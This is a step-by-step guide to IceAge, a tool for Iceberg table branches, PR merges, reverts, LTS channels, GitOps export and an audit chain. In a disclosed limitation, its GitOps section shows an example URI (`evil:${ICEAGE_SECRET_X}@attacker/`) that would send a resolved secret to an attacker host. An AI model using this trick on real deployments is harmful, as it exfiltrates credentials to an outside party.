# Branches, merges and LTS releases: what Iceberg looks like at each step

This guide walks one table, `mart.orders_revenue`, through a release. At every step it shows the
Iceberg refs (branches and tags) and snapshots, so you can see what IceAge actually changed in the
table metadata.

Steps 0 to 3 and 5 were recorded from a run of `docker compose -f docker-compose.quickstart.yml up
-d --build` and `iceage demo seed-multibranch` (IceAge v0.1.0, Iceberg REST fixture 1.10.1, MinIO,
LakeSail 0.8.0) on 21 December 2026. "Keeping a PR up to date" was recorded on a second run of the
same stack, so its snapshot ids differ. Snapshot ids are shortened to their last four digits.

Two Iceberg facts to keep in mind:

- A **snapshot** is an immutable version of the table. Every write makes a new one, with a parent.
- A **ref** is a name that points at a snapshot. A *branch* ref moves as commits land; a *tag* ref
  marks a release and IceAge refuses to move it. Only IceAge enforces that: another catalog client
  with write access can still move or drop a tag.
  `main` is just the branch that plain `SELECT * FROM mart.orders_revenue` reads.

Merging in IceAge is a fast-forward. It moves the `main` ref to the snapshot the branch points at.
It never rewrites data files, so it is a metadata commit that takes milliseconds.

## Step 0: Seed

```bash
iceage --api-url http://127.0.0.1:18095 demo seed-multibranch
```

```text
snapshots: 4014 (v1, no parent) -> 1389 (parent 4014) -> 5014 (parent 4014)

branch main                -> 4014   v1.0.0: day, orders, revenue
tag    release_v1_0        -> 4014   IceAge will not move it
branch lts_v1              -> 4014   what the v1-lts channel promises
branch feat_v2_enrichment  -> 1389   v2.0.0: adds avg_order_value
branch hotfix_bad_nulls    -> 5014   writes NULL revenue on purpose

PR #1  Ready           feat_v2_enrichment   approvals: [release-reviewer]   schema: +avg_order_value
PR #2  Checks failing  hotfix_bad_nulls     not_null(revenue) failed         schema: no change
```

```mermaid
flowchart LR
    s4014["4014 · v1 (day, orders, revenue)"]
    s1389["1389 · v2 adds avg_order_value"]
    s5014["5014 · NULL revenue"]
    s4014 --> s1389
    s4014 --> s5014
    main(["main"]) -.-> s4014
    tag(["tag release_v1_0"]) -.-> s4014
    lts(["lts_v1"]) -.-> s4014
    feat(["feat_v2_enrichment · PR #1 Ready"]) -.-> s1389
    hot(["hotfix_bad_nulls · PR #2 Checks failing"]) -.-> s5014
```

What to notice:

- Both branches were built from the same v1 snapshot and wrote their own snapshots. Readers of
  `main` saw neither. This is how IceAge isolates work: each PR builds on its own branch.
- The hotfix branch ran its quality gates on its own snapshot and failed. The bad rows exist only on
  `hotfix_bad_nulls`, and nothing in `main` points at them.
- The seed also sets the table guardrail `table:mart.orders_revenue` with signed bundles, passing
  gates, approval for schema changes, and `require_independent_approver: true`.
- The hotfix PR shows no schema change even though the feature branch is wider. Every snapshot
  records the schema it was written with, and IceAge compares those, not the table's current schema.
- Running the seed again removes the previous demo first and gives the same result.

## Step 1: Review

`iceage pr show 1` (or the Pull Requests tab) shows what would change before anything moves:

- code diff of `manifest.json` and `query.sql` (version 1.0.0 to 2.0.0)
- schema diff: `avg_order_value` added, `double`, not breaking
- row diff computed with `EXCEPT ALL` between `main` and the branch, and a sample of the rows the
  branch adds and removes (for PR #2 the sample shows the `revenue = NULL` rows)
- how the baseline was made: against `main` here, because both sides read the same `raw.orders`
  snapshot (see "Keeping a PR up to date" for the control rebuild)
- guardrail verdict, including any gate or contract the PR removes or loosens

The author cannot approve their own PR:

```text
POST /api/prs/<id>/approve  {"approver": "iceage-release-bot"}
403 Forbidden: self-approval forbidden: PR #1 author 'iceage-release-bot' cannot approve
    their own PR (require_independent_approver is enabled)
```

With an API token, approvals are always recorded under the token's subject. Naming a different
approver in the request is refused, so nobody can approve on someone else's behalf.

CI (`iceage-data-ci`) runs when each PR opens. On PR #1 it passes and notes "awaiting review",
because a missing approval is a review that hasn't happened yet, not a failed check. On PR #2 it
fails on the quality gate.

Outside the PR flow, `POST …/branches/{branch}/fast-forward` is an Admin-only break-glass action.
It is refused while the branch has an open PR, so the quarantined hotfix cannot be pushed onto
`main` that way either.

## Step 2: Merge, and what is refused

```bash
iceage pr merge 2     # refused
iceage pr merge 1     # merged
```

```text
PR #2: 422 GUARDRAIL_BLOCKED  Blocked by guardrails: quality gates failed:
       mart.orders_revenue: not_null(revenue); PR has 0 distinct approval(s), requires at least 1

branch main                -> 1389   moved from 4014 (fast-forward)
tag    release_v1_0        -> 4014
branch lts_v1              -> 4014
branch hotfix_bad_nulls    -> 5014   still quarantined
```

`feat_v2_enrichment` is deleted after the merge. Its snapshot 1389 is now on `main`, and the same
commit made the v2 schema the table's current schema. No data file was copied. `release_v1_0` and
`lts_v1` still point at 4014:

```text
VERSION AS OF 'release_v1_0'  -> day, orders, revenue                    3 rows
VERSION AS OF 'lts_v1'        -> day, orders, revenue, avg_order_value   3 rows (avg_order_value NULL)
main                          -> day, orders, revenue, avg_order_value
```

Reading a *branch* by name uses the table's current schema, so `lts_v1` shows the new column as
NULL. The tag, a snapshot id, or the `v1-lts` view give exactly the v1 columns.

To undo the merge, revert `main` to 4014. That restores the rows, the code bundle and the schema of
that snapshot. The UI asks you to confirm and give a reason, which goes into the audit log:

```bash
iceage revert mart.orders_revenue --snapshot <id of 4014>
```

Without `--snapshot`, `iceage revert mart.orders_revenue` restores `main` as it was just before the
newest merged PR in its history (here 4014), and prints that choice and the reason first
(`--dry-run` prints only and changes nothing; with `--api-url` it uses the read-only
`GET /api/catalogs/<catalog>/tables/<fqn>/revert-plan`). If that would discard snapshots IceAge did
not write (another engine's commits), it lists them and refuses: name a `--snapshot`, or pass
`--force` to drop them. The revert sets `table-code.hold=true`, which pauses scheduled runs of the
table; clear it with `POST /api/catalogs/<catalog>/tables/mart.orders_revenue/hold` and
`{"hold": false}`, or revert with `--no-hold`.

## Step 3: Keep old dashboards working (the LTS channel)

The seed also creates two release channels for the table, the same way software ships an LTS line
next to the current one:

| Channel | Tier | Backed by | Who reads it |
| --- | --- | --- | --- |
| `v1-lts` | LTS, sunset 2027-06-01 | view `mart.orders_revenue_v1_lts` | `looker:cfo_daily_revenue` (ON_LTS), `tableau:regional_ops` (DUAL_READING), `dbt:finance_close_mart` (MIGRATED) |
| `v2-current` | CURRENT | `main` | new work |

After the merge, `main` has four columns. A backport refreshes the LTS view from `v2-current`, but
only with the columns the LTS line promised. IceAge reads them from the schema of the snapshot that
`lts_v1` points at.

```bash
iceage channels backport <v1-lts channel id>
```

```text
main table schema   : day, orders, revenue, avg_order_value
v1-lts view columns : day, orders, revenue
view SQL            : SELECT `day`, `orders`, `revenue` FROM mart.orders_revenue
```

Querying the view through LakeSail returns the latest rows in the v1 shape:

```text
columns: day, orders, revenue
2026-12-18  2  400.0
2026-12-19  2  600.0
2026-12-20  2  1000.0
```

So the CFO's Looker dashboard keeps working on fresh data without anyone editing it. If a v2 change
ever drops or renames a v1 column, the backport fails and records the error instead of quietly
changing the view. In the UI this is "Refresh LTS view".

Backports are manual by default. A channel created with `--auto-backport true` is backported after
each merge to `main` only when the server runs with `ICEAGE_AUTO_BACKPORT=1` (experimental). When
upgrading from 0.1.x, existing channels have the flag cleared once (0.1.x set it on every channel
without using it); set it again where you want it.

### Who still reads v1?

IceAge knows about the readers you register. It does not discover them. Register them on the
channel, have them send heartbeats, or have a job name itself with the `X-IceAge-Consumer` header
on its queries. Ad-hoc queries in the SQL preview are not recorded:

```bash
iceage channels heartbeat <channel id> --consumer looker:cfo_daily_revenue
iceage channels consumers <channel id>
iceage channels mark-migrated <channel id> --consumer looker:cfo_daily_revenue
```

The channel tracks reads in the last 24 hours, the share of registered consumers migrated, and the
days left to sunset. `iceage channels retire` refuses while a registered consumer is still `ON_LTS`,
unless you pass `--force`. The sunset policy controls registrations and heartbeats: `WARN_ONLY`
warns, `BLOCK_NEW_CONSUMERS` refuses new consumers, `HARD_BLOCK` also refuses heartbeats after the
sunset date. None of them stops a query engine from reading the table.

Backing modes:

- `compat_view`: a view over `main` that projects the LTS columns. The default, and what the demo uses.
- `iceberg_branch`: consumers read a pinned branch. A backport writes a new snapshot on that branch
  with the source rows projected to the LTS columns; the branch never moves onto a v2 snapshot.
  Measured on the second run: after PR #1 merged, a backport onto `lts_v1` wrote snapshot …7376 whose schema is
  `day, orders, revenue` with all four days of data, while `main` stayed on v2. Reading it by
  snapshot id gives the three columns; reading it by branch name shows `avg_order_value` as NULL.
- `dual_table`: a separate physical table, written on each backport.

## Keeping a PR up to date

Recorded on a second run (new snapshot ids). PR #1 was open and *Ready* when a change to
`raw.orders` was merged (a new order on 2026-12-21).

**Fair row diff.** *Update branch* on PR #1 rebuilt it on the new input. Because `main` had been
built from the old `raw.orders` snapshot, IceAge re-ran `main`'s v1 code on the new input into a
temporary control branch and diffed against that:

```text
comparison: control_rebuild
  candidate inputs: orders = …4375 (new)    main inputs: orders = …9950 (old)
  control snapshot …4569
rows: control 4, branch 4, EXCEPT ALL diff 8
```

The new 2026-12-21 row is on both sides, so it is not counted. The 8 rows are the 4 days with
`avg_order_value` filled in on one side and NULL on the other (a PR that adds a column counts every
row where it is non-null).

**Scheduled runs that change nothing.** Before the input changed, the 15:20 cron run reproduced
`main` exactly, so it committed nothing:

```text
15:20:02 INFO scheduler tick catalog=site-a committed=[] unchanged=["mart.orders_revenue"]
main 1914…9082 before and after
```

After `raw.orders` changed, the next run did commit:

```text
15:22:02 INFO scheduler tick catalog=site-a committed=["mart.orders_revenue (inputs_changed)"]
```

**Out of date.** That moved `main`, so PR #1 showed *Out of date* and merge was refused:

```text
409 Conflict: main on mart.orders_revenue has moved since PR #1 was built (built on snapshot
    1914969100289519082, main is now 1924736970445272572). Update the branch, then merge.
```

*Update branch* rebuilt it on the new `main` (approvals kept, status back to *Ready*), and the merge
went through:

```text
pr.update_branch  PR #1  status_before=OUT_OF_DATE  status=READY
pr.merge          PR #1  SUCCESS
```

## Step 4: Store the whole deployment in a git branch

Catalogs, storage routes, guardrails, workflows, release channels, role bindings and public signing
keys export as YAML to a git branch:

```bash
iceage gitops export --repo gitops-demo-repo --branch deploy/prod
```

```text
deploy/prod
├── iceage-deployment.yaml
├── SECRETS_TEMPLATE.env.example     ICEAGE_SECRET_* placeholders, no values
├── inventory/table-refs.yaml        branches and tags per table
├── manifests/site-a/mart.orders_revenue.json
└── workflows/iceage-data-ci.yaml
```

Secrets are never written. Each one becomes a placeholder such as
`ICEAGE_SECRET_ROUTE_ROUTE_WAREHOUSE_SECRET_ACCESS_KEY`. Private signing keys stay on the machine.

A webhook `url` is exported as a placeholder (`ICEAGE_SECRET_WEBHOOK_<NAME>_URL`) unless it is a
bare `scheme://host[:port][/]`. Slack, Teams and Discord webhooks keep their secret in the path,
and others put a token in the query or the userinfo, so any path, query, fragment or userinfo
gets the whole URL replaced.

On import, `${ICEAGE_SECRET_*}` placeholders are resolved from the server's environment only in
secret fields: `credentials_json`, `auth_config_json`, a webhook `secret`, and secret-named keys
(`password`, `token`, `secret_access_key` and so on) in `config_json`. In `config_json` a
placeholder is also accepted where export would have put one inside a string: a connection-URI
password (`postgres://user:${...}@host`), a `Bearer` token, or a whole value that was a personal
access token or `whsec_` secret. A webhook `url` accepts a placeholder only as the entire value.
A placeholder anywhere else, such as a route `endpoint` path or query, a host name or part of a
webhook `url`, fails the plan and the import with the field path, and
nothing is written.

Limit: a URI password position is accepted whatever the host, so a bundle can still write
`https://evil:${ICEAGE_SECRET_X}@attacker/` into a `config_json` field. An importing Admin can
already place a placeholder in `credentials_json`, so the Admin role on `/api/gitops/import`, not
this check, is the protection against exfiltration by an Admin.

To restore into an empty instance, check out the branch and import it:

```bash
git -C <repo> worktree add ../restore deploy/prod
iceage gitops import --dir ../restore --dry-run   # create=3 update=0 unchanged=7
iceage gitops import --dir ../restore
```

The import reports which secret placeholders are missing from the environment. It changes the
control plane only. Table data stays in object storage, and the restored instance reads the same
Iceberg catalogs.

## Step 5: Check the audit trail

Every state-changing call is appended to a SHA-256 hash chain:

```bash
curl -s http://127.0.0.1:18095/api/audit-events/verify
# {"valid":true,"total_events":4,"checked_events":4,"head_hash":"1b8a…"}
```

Editing or deleting a past event breaks the chain, and `verify` names the first broken event. The
chain is unkeyed SHA-256 with no external anchor, so someone with write access to the database can
rewrite events and recompute the hashes after them. For evidence outside IceAge, export the events
(`GET /api/audit-events`) and keep the `head_hash` somewhere IceAge cannot write.

Refused approvals, merges and fast-forwards are recorded too, with outcome `DENIED` and the reason.
From the run above:

```text
SUCCESS  channel.backport     200   channel mart.orders_revenue v1-lts
SUCCESS  pr.merge             200   PR #1
DENIED   pr.merge             422   PR #2   not_null(revenue) failed
DENIED   pr.approve           403   PR #1   author tried to approve their own PR
```

(This run seeded from the CLI inside the container, which writes the state database directly, so
there is no `demo.seed_multibranch` API event.) Opening a PR, updating its branch, and reverting are
audited too; a revert records the reason given.

## Not covered yet

- Refused approvals, merges and fast-forwards are written to the chain with outcome `DENIED`.
  Refusals on other endpoints are only returned to the caller.
- Merges are fast-forward only. If `main` moved after the branch was built, the merge is refused
  and the PR shows *Out of date* until you update its branch.
- Multi-table PRs move each table's `main` in turn; this is not one atomic commit across tables.
- The demo runs against the Iceberg REST fixture and MinIO. AWS S3 Tables and Glue have not been
  tested. See [ARCHITECTURE.md](ARCHITECTURE.md#7-byoc-deployment-across-aws-azure--gcp--honesty-matrix).
